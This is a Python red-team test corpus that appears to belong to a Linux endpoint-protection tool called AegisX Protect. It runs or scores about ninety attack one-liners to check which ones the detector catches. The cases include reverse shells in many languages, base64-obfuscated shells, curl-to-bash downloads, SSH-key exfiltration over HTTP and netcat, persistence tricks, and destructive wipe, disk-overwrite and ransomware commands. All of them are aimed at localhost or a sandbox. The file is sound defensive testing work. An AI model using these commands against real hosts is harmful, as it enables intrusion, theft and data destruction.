"""Red-team coverage corpus for AegisX Protect: what is caught, what slips through.

Each case is a common Linux attack technique in a *harmless* form:
  * every network target is a closed port on 127.0.0.1 (refused instantly),
  * persistence lands in a throw-away HOME, never your real one,
  * destructive techniques (rm -rf /, dd, encrypting files, docker escape) are
    never executed — they are "static": scored by the same rules, not run.

"run" cases are typed into a plain `bash -s`, the way a person (or an exploit)
types into a shell, so AegisX sees exactly the child processes that would exist.
A Guardian runs in-process with the real eBPF exec stream (if installed) and the
persistence monitor pointed at the throw-away HOME.

    apps/api/.venv/bin/python labs/redteam/corpus.py [--json] [--only ID]

Stop the real `aegisx-protect` service first, or it will alert on these too.
"""

from __future__ import annotations

import argparse
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
from dataclasses import dataclass
from pathlib import Path

DEV = "/dev/" + "tcp"  # keep the literal out of this runner's own command line
LH = "127.0.0.1"
P = 9  # closed port: every connection is refused


@dataclass(frozen=True)
class Case:
    id: str
    tactic: str
    name: str
    command: str
    mode: str = "run"       # "run" (executed, harmless) | "static" (scored, never run)
    expect: str = "alert"   # "alert" (popup, >= 60) | "note" (recorded, >= 30) | "quiet"
    #                         "dev" (ordinary developer work: may be recorded, never a popup)
    needs: tuple[str, ...] = ()  # tools that must be installed to run it for real


B64_RS = "YmFzaCAtaSA+JiAvZGV2L3RjcC8xMjcuMC4wLjEvOSAwPiYx"  # bash -i >& /dev/tcp/127.0.0.1/9 0>&1
CASES: list[Case] = [
    # ---- reverse / bind shells ----
    Case("RS01", "execution", "bash -c reverse shell", f"bash -c 'bash -i >& {DEV}/{LH}/{P} 0>&1'"),
    Case("RS02", "execution", "sh over /dev/udp", f"bash -c 'sh -i >& /dev/udp/{LH}/{P} 0>&1'"),
    Case("RS03", "execution", "netcat -e", f"nc -e /bin/sh {LH} {P}"),
    Case("RS04", "execution", "ncat --exec", f"ncat {LH} {P} --exec /bin/bash"),
    Case("RS05", "execution", "mkfifo + nc", f"rm -f /tmp/axf; mkfifo /tmp/axf; cat /tmp/axf | /bin/sh -i 2>&1 | nc {LH} {P} > /tmp/axf; rm -f /tmp/axf"),
    Case("RS06", "execution", "python subprocess shell", "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"%s\",%d));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);subprocess.call([\"/bin/sh\",\"-i\"])'" % (LH, P)),
    Case("RS07", "execution", "python pty.spawn shell", "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"%s\",%d));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")'" % (LH, P)),
    Case("RS08", "execution", "perl socket shell", "perl -e 'use Socket;$i=\"%s\";$p=%d;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");exec(\"/bin/sh -i\");};'" % (LH, P)),
    Case("RS09", "execution", "php fsockopen shell", "php -r '$s=fsockopen(\"%s\",%d);exec(\"/bin/sh -i <&3 >&3 2>&3\");'" % (LH, P), "static"),
    Case("RS10", "execution", "ruby TCPSocket shell", "ruby -rsocket -e 'f=TCPSocket.open(\"%s\",%d).to_i;exec sprintf(\"/bin/sh -i <&%%d >&%%d\",f,f)'" % (LH, P), "static"),
    Case("RS11", "execution", "socat exec pty", f"socat tcp-connect:{LH}:{P} exec:/bin/sh,pty,stderr"),
    Case("RS12", "execution", "gawk /inet/tcp shell", "gawk 'BEGIN{s=\"/inet/tcp/0/%s/%d\";while((s|&getline c)>0){while((c|&getline)>0)print $0|&s;close(c)}}'" % (LH, P)),
    Case("RS13", "execution", "telnet pipe shell", f"telnet {LH} {P} | /bin/sh | telnet {LH} {P + 1}", needs=("telnet",)),
    Case("RS14", "execution", "openssl s_client shell", f"openssl s_client -quiet -connect {LH}:{P} 2>/dev/null | /bin/sh 2>&1 | openssl s_client -quiet -connect {LH}:{P + 1}"),
    Case("RS15", "execution", "node net shell", "node -e 'var n=require(\"net\"),c=require(\"child_process\").spawn(\"/bin/sh\",[]);var s=n.connect(%d,\"%s\",()=>{s.pipe(c.stdin);c.stdout.pipe(s)})'" % (P, LH), "static"),
    Case("RS16", "execution", "zsh ztcp shell", f"zsh -c 'zmodload zsh/net/tcp && ztcp {LH} {P} && zsh >&$REPLY 2>&$REPLY 0>&$REPLY'", "static"),
    Case("RS17", "execution", "bash fd read loop", f"bash -c 'exec 5<>{DEV}/{LH}/{P}; cat <&5 | while read l; do $l 2>&5 >&5; done'"),
    Case("RS18", "execution", "brace-expansion shell", f"bash -c '{{bash,-i}}>&{DEV}/{LH}/{P} 0>&1'"),
    Case("RS19", "execution", "quoted-name shell", f"b''ash -c 'bash -i >& {DEV}/{LH}/{P} 0>&1'"),
    Case("RS20", "execution", "glob-name shell", f"/bin/b?sh -c 'bash -i >& {DEV}/{LH}/{P} 0>&1'"),
    # ---- obfuscation ----
    Case("OB01", "defense-evasion", "base64 → bash pipe", f"echo {B64_RS} | base64 -d | bash"),
    Case("OB02", "defense-evasion", "bash -c \"$(base64 -d)\"", f"bash -c \"$(echo {B64_RS} | base64 -d)\""),
    Case("OB03", "defense-evasion", "rev → sh pipe", "echo 'di' | rev | sh"),
    Case("OB04", "defense-evasion", "gzip+base64 → sh", "echo H4sIAAAAAAAAA8tMAQBbEfWQAgAAAA== | base64 -d | gunzip | sh", expect="alert"),
    Case("OB05", "defense-evasion", "python exec(b64decode)", "python3 -c \"exec(__import__('base64').b64decode('aW1wb3J0IG9zO29zLnN5c3RlbSgnaWQnKQ=='))\""),
    Case("OB06", "defense-evasion", "xxd -r → sh", "echo 6964 | xxd -r -p | sh", needs=("xxd",)),
    # ---- download & execute ----
    Case("DL01", "execution", "curl | bash", f"curl -fsS http://{LH}:{P}/x | bash"),
    Case("DL02", "execution", "wget -O- | sh", f"wget -qO- http://{LH}:{P}/x | sh"),
    Case("DL03", "execution", "download, chmod +x, run", f"curl -fsS http://{LH}:{P}/x -o /tmp/axdl; chmod +x /tmp/axdl; /tmp/axdl; rm -f /tmp/axdl"),
    Case("DL04", "execution", "bash <(curl …)", f"bash <(curl -fsS http://{LH}:{P}/x)"),
    Case("DL05", "execution", "python urlopen exec", "python3 -c \"import urllib.request;exec(urllib.request.urlopen('http://%s:%d/x').read())\"" % (LH, P)),
    Case("DL06", "execution", "run a copy from /dev/shm", "cp /usr/bin/sleep /dev/shm/axs && /dev/shm/axs 2; rm -f /dev/shm/axs"),
    # ---- fileless ----
    Case("FL01", "defense-evasion", "memfd exec", "python3 -c \"import os;f=os.memfd_create('k');os.write(f,open('/usr/bin/sleep','rb').read());os.execv('/proc/self/fd/%d'%f,['k','2'])\""),
    Case("FL02", "defense-evasion", "deleted binary still running", "cp /usr/bin/sleep /tmp/axdel && { /tmp/axdel 3 & } ; sleep 0.3; rm -f /tmp/axdel; sleep 2"),
    Case("FL03", "defense-evasion", "kworker masquerade", "bash -c 'exec -a \"[kworker/u8:1]\" sleep 2'"),
    # ---- persistence (throw-away HOME) ----
    Case("PE01", "persistence", "bashrc runs /tmp payload", "echo 'nohup /tmp/.ax >/dev/null 2>&1 &' >> ~/.bashrc"),
    Case("PE02", "persistence", "XDG autostart entry", "mkdir -p ~/.config/autostart && printf '[Desktop Entry]\\nExec=/tmp/.ax\\n' > ~/.config/autostart/upd.desktop"),
    Case("PE03", "persistence", "systemd user unit", "mkdir -p ~/.config/systemd/user && printf '[Service]\\nExecStart=/dev/shm/.ax\\n' > ~/.config/systemd/user/upd.service"),
    Case("PE04", "persistence", "SSH authorized_keys added", "mkdir -p ~/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAxQ attacker@evil' >> ~/.ssh/authorized_keys"),
    Case("PE05", "persistence", "LD_PRELOAD in profile", "echo 'export LD_PRELOAD=/tmp/.ax.so' >> ~/.profile"),
    Case("PE06", "persistence", "sudo alias hijack", "echo \"alias sudo='/tmp/.ax'\" >> ~/.bashrc"),
    Case("PE07", "persistence", "cron @reboot curl|sh", "@reboot curl -fsSL http://%s:%d/x | sh" % (LH, P), "static"),
    # ---- covering tracks ----
    Case("DE01", "defense-evasion", "history to /dev/null", "ln -sf /dev/null ~/.bash_history"),
    Case("DE02", "defense-evasion", "shred shell history", "touch ~/.bash_history && shred -u ~/.bash_history"),
    Case("DE03", "defense-evasion", "stop AegisX", "systemctl --user stop aegisx-protect.service", "static"),
    Case("DE04", "defense-evasion", "kill AegisX", "pkill -f aegisx_api.protect", "static"),
    Case("DE05", "defense-evasion", "timestomp", "touch -r /bin/ls /tmp/axts; rm -f /tmp/axts", expect="note"),
    Case("DE06", "defense-evasion", "firewall off", "ufw disable", "static"),
    Case("DE07", "defense-evasion", "SELinux permissive", "setenforce 0", "static"),
    # ---- credential access / discovery ----
    Case("CR01", "credential-access", "read SSH private key", "mkdir -p ~/.ssh && echo k > ~/.ssh/id_ed25519 && cat ~/.ssh/id_ed25519 >/dev/null", expect="note"),
    Case("CR02", "credential-access", "exfil SSH key over HTTP", "mkdir -p ~/.ssh && echo k > ~/.ssh/id_ed25519 && curl -fsS -X POST --data-binary @$HOME/.ssh/id_ed25519 http://%s:%d/" % (LH, P)),
    Case("CR03", "credential-access", "copy browser passwords DB", "mkdir -p ~/.config/google-chrome/Default && echo x > ~/.config/google-chrome/Default/'Login Data' && cp ~/.config/google-chrome/Default/'Login Data' /tmp/axld; rm -f /tmp/axld"),
    Case("CR04", "credential-access", "read /etc/shadow", "cat /etc/shadow 2>/dev/null", expect="note"),
    Case("CR05", "discovery", "hunt for private keys", "find ~ -name 'id_*' 2>/dev/null", expect="note"),
    Case("CR06", "discovery", "SUID search", "find /usr/bin -perm -4000 2>/dev/null", expect="note"),
    Case("CR07", "discovery", "capabilities search", "getcap -r /usr/bin 2>/dev/null", expect="note"),
    # ---- privilege escalation ----
    Case("PR01", "privilege-escalation", "docker mounts host root", "docker run --rm -v /:/host alpine chroot /host sh", "static"),
    Case("PR02", "privilege-escalation", "setuid shell", "chmod u+s /bin/bash", "static"),
    # ---- C2 / exfiltration ----
    Case("EX01", "exfiltration", "tar home to netcat", f"tar cz ~/.ssh 2>/dev/null | nc {LH} {P}"),
    Case("EX02", "exfiltration", "serve home to the network", "cd ~ && timeout 2 python3 -m http.server 8765 --bind 0.0.0.0", expect="alert"),
    # ---- impact (never run) ----
    Case("IM01", "impact", "wipe root", "rm -rf --no-preserve-root /", "static"),
    Case("IM02", "impact", "overwrite disk", "dd if=/dev/zero of=/dev/sda bs=1M", "static"),
    Case("IM03", "impact", "encrypt home (ransomware)", "find ~ -type f -exec openssl enc -aes-256-cbc -pass pass:x -in {} -out {}.enc \\;", "static"),
    Case("IM04", "impact", "shred documents", "shred -u -z ~/Documents/*", "static"),
    Case("IM05", "impact", "crypto miner", "./xmrig -o stratum+tcp://pool.example:3333 -u wallet", "static"),
    Case("IM06", "impact", "force-delete Documents (throw-away HOME)",
         "mkdir -p ~/Documents/x && touch ~/.bashrc ~/Documents/x/a && rm -rf ~/Documents"),
    # ---- user-supplied evasion set (harmless payloads: id/uname/whoami) ----
    Case("EV01", "evasion", "argv[0] disguised as kworker", "bash -c 'exec -a \"[kworker/2:1-events]\" id'"),
    Case("EV02", "evasion", "run via throw-away /tmp symlink", "ln -sf /usr/bin/uname /tmp/.sys_probe_02 && /tmp/.sys_probe_02 -r >/dev/null && rm -f /tmp/.sys_probe_02"),
    Case("EV03", "evasion", "relative ./ path", "(cd /usr/bin && ./whoami >/dev/null)", expect="quiet"),
    Case("EV04", "evasion", "script via process substitution", "bash <(printf 'id >/dev/null\\nuname -m >/dev/null\\n')", expect="note"),
    Case("EV05", "evasion", "commands on a shell's stdin", "printf 'id\\npwd\\n' | sh >/dev/null", expect="note"),
    Case("EV06", "evasion", "write to an unlinked open file", "exec 4>/tmp/.fd_ghost_06 && rm -f /tmp/.fd_ghost_06 && printf 'fd_test\\n' >&4 && exec 4>&-", expect="note"),
    Case("EV07", "evasion", "python spawn, new session", "python3 -c 'import os, subprocess; subprocess.Popen([\"id\"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True).wait()'", expect="note"),
    Case("EV08", "evasion", "setsid -f detach", "setsid -f bash -c 'sleep 2; uname -n >/dev/null'", expect="note"),
    Case("EV09", "evasion", "slow reads of system files", "for p in /etc/passwd /etc/group /proc/version; do head -n 2 \"$p\" >/dev/null; sleep 1.5; done", expect="note"),
    Case("EV10", "evasion", "PATH with an empty temp dir first", "mkdir -p /tmp/.empty_path_10 && PATH=\"/tmp/.empty_path_10:/usr/bin\" env id >/dev/null && rmdir /tmp/.empty_path_10", expect="note"),
    Case("EV11", "evasion", "script from a deleted file", "echo 'id >/dev/null' > /tmp/.axg; exec 4</tmp/.axg; rm -f /tmp/.axg; bash /dev/fd/4; exec 4<&-"),
    Case("EV12", "evasion", "PATH with a fake sudo in temp", "mkdir -p /tmp/.axp && ln -sf /usr/bin/true /tmp/.axp/sudo && PATH=/tmp/.axp:/usr/bin env true; rm -rf /tmp/.axp"),
    Case("EV13", "evasion", "harmless steps, one origin", "head -n1 /etc/passwd /etc/group >/dev/null; uname -r >/dev/null; setsid -f bash -c 'sleep 0.3; bash <(printf \"id >/dev/null\\n\")'; sleep 1"),
    Case("EV14", "evasion", "echo a command into sh", "echo 'echo hi >/dev/null' | sh", expect="note"),
    Case("EV15", "evasion", "hidden script in /tmp", "printf '#!/bin/sh\\nsleep 0.1\\n' > /tmp/.axh.sh; chmod +x /tmp/.axh.sh; /tmp/.axh.sh; rm -f /tmp/.axh.sh"),
    Case("EV17", "evasion", "LD_PRELOAD from /tmp", "cp /usr/lib64/libz.so.1 /tmp/.axpre.so; LD_PRELOAD=/tmp/.axpre.so ls >/dev/null; rm -f /tmp/.axpre.so"),
    Case("EV18", "evasion", "LD_PRELOAD, library missing", "LD_PRELOAD=/tmp/fake_hook.so ls >/dev/null", expect="note"),
    Case("OK09", "benign", "own environment", "cat /proc/self/environ >/dev/null", expect="quiet"),
    Case("EV19", "evasion", "copied program in /var/tmp", "cp /usr/bin/id /var/tmp/ax_sys_check && /var/tmp/ax_sys_check >/dev/null; rm -f /var/tmp/ax_sys_check"),
    Case("OK10", "benign", "compile and run in /tmp", "D=$(mktemp -d); echo 'int main(){return 0;}' > $D/h.c; gcc $D/h.c -o $D/hello && $D/hello; cd $D && gcc h.c -o rel && ./rel", mode="run", expect="dev", needs=("gcc",)),
    Case("OK11", "benign", "go run", "D=$(mktemp -d); echo 'package main\nfunc main(){}' | sed 's/\\\\n/\\n/' > $D/h.go; go run $D/h.go", expect="dev", needs=("go",)),
    Case("OK12", "benign", "venv in /tmp", "D=$(mktemp -d); python3 -m venv --without-pip $D/v && $D/v/bin/python3 -c 'print(1)' >/dev/null", expect="dev"),
    Case("OK08", "benign", "LD_PRELOAD a system library", "LD_PRELOAD=/usr/lib64/libz.so.1 ls >/dev/null", expect="quiet"),
    Case("EV16", "evasion", "python one-liner dials out", "python3 -c 'import socket; s=socket.socket(); s.connect((\"127.0.0.1\",9))'", expect="note"),
    Case("CR09", "credential-access", "harvest environments", "grep -as TOKEN_X /proc/[0-9]*/environ >/dev/null 2>&1"),
    Case("CR08", "credential-access", "read shadow and ssh key", "cat /etc/shadow ~/.ssh/id_rsa"),
    # ---- benign controls: must stay quiet ----
    Case("OK01", "benign", "list files", "ls -la ~ >/dev/null", expect="quiet"),
    Case("OK02", "benign", "encode (not decode) base64", "echo hello | base64 >/dev/null", expect="quiet"),
    Case("OK03", "benign", "local web request", f"curl -fsS http://{LH}:{P}/ -o /dev/null", expect="quiet"),
    Case("OK04", "benign", "python one-liner", "python3 -c 'print(sum(range(10)))' >/dev/null", expect="quiet"),
    Case("OK05", "benign", "git status", "git status >/dev/null 2>&1", expect="quiet"),
    Case("OK07", "benign", "what configure scripts ask", "uname -s >/dev/null; uname -m >/dev/null; id -u >/dev/null; hostname >/dev/null; T=/tmp/axok7; echo x > $T; rm -f $T", expect="quiet"),
    Case("OK06", "benign", "shell loop", "for i in 1 2 3; do echo $i; done >/dev/null", expect="quiet"),
]


_GUARD_MARK = {"MEMFD": "memfd", "SHM": "/dev/shm/", "SHELL_SOCKET": DEV}


def _band(score: int) -> str:
    return "alert" if score >= 60 else "note" if score >= 30 else "quiet"


def run_corpus(only: str | None = None, shard: tuple[int, int] = (0, 1)
               ) -> list[dict[str, object]]:
    sandbox = Path(tempfile.mkdtemp(prefix="aegisx-redteam-"))
    home = sandbox / "home"
    home.mkdir()
    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        os.environ[name] = str(sandbox / name.lower())
    from aegisx_api.protect.config import ProtectConfig
    from aegisx_api.protect.daemon import Guardian, Popups, read_events
    from aegisx_api.protect.execstream import ExecStream, helper_usable
    from aegisx_api.protect.persistence import PersistenceMonitor, command_findings
    from aegisx_api.protect.procscan import ProcInfo

    guardian = Guardian(ProtectConfig(watch_dirs=[], temp_dirs=[], initial_scan_hours=0.0)
                        .validate(), popups=Popups(enabled=False), verbose=False)

    class _NoCron:
        def read(self) -> list[str]:
            return []

    guardian.persistence = PersistenceMonitor(guardian.engine, home=home, crontab=_NoCron())  # type: ignore[arg-type]
    guardian.persistence.check()  # baseline of the empty throw-away HOME
    stream = ExecStream(on_fork=guardian.chain.fork) if helper_usable() else None
    if stream is not None and stream.start():
        guardian.exec_stream = stream
    source = "ebpf" if guardian.exec_stream is not None else "polling"

    def pump(seconds: float) -> None:
        end = time.monotonic() + seconds
        while time.monotonic() < end:
            guardian.drain_exec_stream()
            guardian.check_new_processes()
            guardian.poll_guard()
            time.sleep(0.05)
        # A busy sweep above can outlast the window: whatever arrived meanwhile belongs to
        # this case, not to the next one.
        guardian.drain_exec_stream()

    # Only events from the case's own process tree count (the machine keeps running
    # other things while the corpus runs).
    tree: set[int] = set()
    original = guardian.handle_exec

    from aegisx_api.protect.procscan import read_proc

    def tracking(event):  # type: ignore[no-untyped-def]
        parent, hops = event.ppid, 0
        while parent not in tree and parent > 1 and hops < 4:  # forked subshells: no exec event
            info = read_proc(parent)
            parent, hops = (info.ppid if info else 0), hops + 1
        # setsid re-parents to systemd; the kernel's fork record still knows the case.
        if parent in tree or guardian.chain.origin(event.pid) in tree:
            tree.add(event.pid)
        return original(event)

    guardian.handle_exec = tracking  # type: ignore[method-assign]
    rows: list[dict[str, object]] = []
    env = {**os.environ, "HOME": str(home), "HISTFILE": str(home / ".bash_history")}
    pump(1.0)
    for number, case in enumerate(CASES):
        if (only and case.id != only) or number % shard[1] != shard[0]:
            continue
        guardian.guard_shown.clear()
        guardian.noted.clear()
        guardian.chain.reset()  # every case is its own story; the runner is not the attacker
        before = len(read_events(100000))
        blocked = False
        mode = case.mode
        missing = [t for t in case.needs if shutil.which(t) is None]
        if mode == "run" and missing:
            mode = "static"  # tool not installed here: score the command instead of running it
        if mode == "static":
            if case.id.startswith("PE"):
                found = command_findings(guardian.engine, case.command.split(None, 1)[1])
                score = max((f.score for f in found), default=0)
                rules = [f.rule_id for f in found]
            else:
                verdict = guardian.inspector.inspect(
                    ProcInfo(1, 1, os.getuid(), 1, "/usr/bin/bash", ["bash", "-c", case.command], "/"))
                score, rules = verdict.score, [f.rule_id for f in verdict.findings]
        else:
            # From a file, not a pipe: "a shell fed by a pipe" is itself a thing we detect.
            typed = sandbox / f"{case.id}.txt"
            typed.write_text(case.command + "\n")
            proc = subprocess.Popen(["bash", "-s"], stdin=typed.open(), stdout=subprocess.DEVNULL,
                                    stderr=subprocess.DEVNULL, cwd=home, env=env, text=True,
                                    start_new_session=True)
            tree.clear()
            tree.add(proc.pid)
            end = time.monotonic() + 6  # look while it runs, as the daemon does
            while proc.poll() is None and time.monotonic() < end:
                pump(0.1)
            pump(1.5)
            guardian.check_persistence()
            for sig in (18, 9):  # SIGCONT then SIGKILL the whole case group
                try:
                    os.killpg(proc.pid, sig)
                except (ProcessLookupError, PermissionError):
                    pass
            proc.wait()
            new = read_events(100000)[before:]
            score, rules = 0, []
            for event in new:
                if event["kind"] == "exec_blocked":  # the kernel guard refused it: never ran
                    # The guard log is shared by parallel shards: match technique to case.
                    if _GUARD_MARK[str(event["reason"])] not in case.command:
                        continue
                    blocked = True
                    rules.append(f"BLOCKED:{event['reason']}")
                if event["kind"] in ("process_flagged", "process_noted") and event.get("pid") not in tree:
                    continue
                if event["kind"] in ("process_flagged", "process_noted", "persistence_flagged"):
                    if int(event["score"]) > score:  # type: ignore[call-overload]
                        score = int(event["score"])  # type: ignore[call-overload]
                    rules += [f["rule"] for f in event.get("findings", [])]  # type: ignore[union-attr,index]
        got = "block" if blocked else _band(score)
        ok = got in ("quiet", "note") if case.expect == "dev" else \
            (got == case.expect) if case.expect == "quiet" else (
            {"block": 3, "alert": 2, "note": 1, "quiet": 0}[got] >= {"alert": 2, "note": 1}[case.expect])
        rows.append({"id": case.id, "tactic": case.tactic, "name": case.name, "mode": mode,
                     "expect": case.expect, "got": got, "score": score, "ok": ok,
                     "rules": sorted(set(rules))})
    if guardian.exec_stream is not None:
        guardian.exec_stream.close()
    shutil.rmtree(sandbox, ignore_errors=True)
    for path in ("/tmp/axf", "/tmp/axdl", "/tmp/axdel", "/tmp/axts", "/tmp/axld", "/dev/shm/axs"):
        try:
            os.unlink(path)
        except OSError:
            pass
    rows.append({"id": "_source", "source": source})
    return rows


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--json", action="store_true")
    parser.add_argument("--only")
    parser.add_argument("--shard", default="0/1", help="I/N: run every Nth case (parallel runs)")
    args = parser.parse_args()
    index, total = (int(x) for x in args.shard.split("/"))
    rows = run_corpus(args.only, (index, total))
    source = rows.pop()["source"]
    if args.json:
        print(json.dumps({"source": source, "rows": rows}, ensure_ascii=False))
        return 0
    print(f"exec source: {source}")
    for r in rows:
        mark = "✓" if r["ok"] else "✗"
        print(f"{mark} {r['id']:5} {r['mode']:6} expect={r['expect']:5} got={r['got']:5} "
              f"{r['score']:3}  {r['name']:32} {','.join(r['rules'])[:60]}")
    bad = [r for r in rows if not r["ok"]]
    print(f"\n{len(rows) - len(bad)}/{len(rows)} as expected; {len(bad)} gaps")
    return 1 if bad else 0


if __name__ == "__main__":
    sys.exit(main())
